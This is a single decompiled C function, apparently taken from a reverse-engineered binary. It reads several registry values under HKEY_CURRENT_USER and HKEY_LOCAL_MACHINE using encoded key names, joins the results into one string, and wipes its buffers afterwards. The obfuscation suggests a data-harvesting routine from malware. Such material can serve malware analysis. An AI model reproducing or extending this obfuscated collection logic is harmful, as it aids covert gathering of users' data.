char *sub_10259140()
{
  __int16 ***v0; // ebx
  wchar_t *v2; // eax
  wchar_t *v3; // esi
  wchar_t *v4; // eax
  char *v5; // ecx
  __int16 v6; // ax
  wchar_t *v7; // eax
  wchar_t *v8; // esi
  wchar_t *v9; // eax
  char *v10; // ecx
  __int16 v11; // ax
  wchar_t *v12; // eax
  wchar_t *v13; // esi
  wchar_t *v14; // eax
  char *v15; // ecx
  __int16 v16; // ax
  wchar_t *v17; // eax
  wchar_t *v18; // esi
  wchar_t *v19; // eax
  char *v20; // ecx
  __int16 v21; // ax
  wchar_t *v22; // eax
  wchar_t *v23; // esi
  wchar_t *v24; // eax
  char *v25; // ecx
  __int16 v26; // ax
  int v27; // esi
  size_t v28; // edi
  __int16 **v29; // edx
  __int16 *v30; // ecx
  __int16 v31; // ax
  char *v32; // edi
  int v33; // edx
  const unsigned __int16 *v34; // edx
  const unsigned __int16 *v35; // esi
  unsigned __int16 v36; // ax
  unsigned int v37; // edx
  char *v38; // edi
  __int16 v39; // ax
  int v40; // [esp+4h] [ebp-8h]
  int v41; // [esp+8h] [ebp-4h]
  int i; // [esp+8h] [ebp-4h]

  v0 = (__int16 ***)malloc(0x10u);
  if ( sub_10235970(v0) != 0 )
  {
    v2 = (wchar_t *)sub_10255AF0("IJUld~", aFYZ_1, HKEY_CURRENT_USER);
    v3 = v2;
    if ( v2 != nullptr )
    {
      v4 = sub_10238EE0(v2, 0);
      sub_102353C0((int)v0, (int)v4);
      v5 = (char *)v3;
      do
      {
        v6 = *(_WORD *)v5;
        v5 += 2;
      }
      while ( v6 != 0 );
      memset(v3, 0, 2 * ((v5 - (char *)(v3 + 1)) >> 1));
      free(v3);
    }
    v7 = (wchar_t *)sub_10255AF0("IJUld~", aFYZ_1, HKEY_LOCAL_MACHINE);
    v8 = v7;
    if ( v7 != nullptr )
    {
      v9 = sub_10238EE0(v7, 1);
      sub_102353C0((int)v0, (int)v9);
      v10 = (char *)v8;
      do
      {
        v11 = *(_WORD *)v10;
        v10 += 2;
      }
      while ( v11 != 0 );
      memset(v8, 0, 2 * ((v10 - (char *)(v8 + 1)) >> 1));
      free(v8);
    }
    v12 = (wchar_t *)sub_10255AF0("I`hy`uj|r~a~i$Uld~", aFYZ_2, HKEY_LOCAL_MACHINE);
    v13 = v12;
    if ( v12 != nullptr )
    {
      v14 = sub_10238EE0(v12, 2);
      sub_102353C0((int)v0, (int)v14);
      v15 = (char *)v13;
      do
      {
        v16 = *(_WORD *)v15;
        v15 += 2;
      }
      while ( v16 != 0 );
      memset(v13, 0, 2 * ((v15 - (char *)(v13 + 1)) >> 1));
      free(v13);
    }
    v17 = (wchar_t *)sub_10255AF0("K|wapJxhwdorhm_bdzdgUld~", aFYZLgX_1, HKEY_LOCAL_MACHINE);
    v18 = v17;
    if ( v17 != nullptr )
    {
      v19 = sub_10238EE0(v17, 3);
      sub_102353C0((int)v0, (int)v19);
      v20 = (char *)v18;
      do
      {
        v21 = *(_WORD *)v20;
        v20 += 2;
      }
      while ( v21 != 0 );
      memset(v18, 0, 2 * ((v20 - (char *)(v18 + 1)) >> 1));
      free(v18);
    }
    v22 = (wchar_t *)sub_10255AF0("XZ^_MU^MT@HRC", "[fwl}ral;Hgmd{tcd~c}", HKEY_CURRENT_USER);
    v23 = v22;
    if ( v22 != nullptr )
    {
      v24 = sub_10238EE0(v22, 4);
      sub_102353C0((int)v0, (int)v24);
      v25 = (char *)v23;
      do
      {
        v26 = *(_WORD *)v25;
        v25 += 2;
      }
      while ( v26 != 0 );
      memset(v23, 0, 2 * ((v25 - (char *)(v23 + 1)) >> 1));
      free(v23);
    }
    v27 = (int)v0[1];
    if ( v27 != 0 )
    {
      v28 = 1;
      if ( v27 > 0 )
      {
        v29 = *v0;
        do
        {
          v30 = *v29;
          v41 = (int)(*v29 + 1);
          do
            v31 = *v30++;
          while ( v31 != 0 );
          ++v29;
          v28 += (((int)v30 - v41) >> 1) + 11;
          --v27;
        }
        while ( v27 != 0 );
      }
      v32 = (char *)calloc(v28, 2u);
      v40 = (int)v32;
      if ( v32 != nullptr )
      {
        v33 = 0;
        for ( i = 0; v33 < (int)v0[1]; i = v33 )
        {
          v34 = (const unsigned __int16 *)(*v0)[v33];
          if ( v34 != nullptr && wcslen(v34) > 2 )
          {
            v35 = v34;
            do
              v36 = *v34++;
            while ( v36 != 0 );
            v37 = (char *)v34 - (char *)v35;
            v38 = v32 - 2;
            do
            {
              v39 = *((_WORD *)v38 + 1);
              v38 += 2;
            }
            while ( v39 != 0 );
            qmemcpy(v38, v35, v37);
            v32 = (char *)v40;
            sub_1023B370(v40, "vg~z$~c}itt");
          }
          v33 = i + 1;
        }
      }
      sub_10235710((int)v0, 1);
      free(v0);
      return v32;
    }
    else
    {
      sub_10235710((int)v0, 0);
      free(v0);
      return nullptr;
    }
  }
  else
  {
    if ( v0 != nullptr )
      free(v0);
    return nullptr;
  }
}
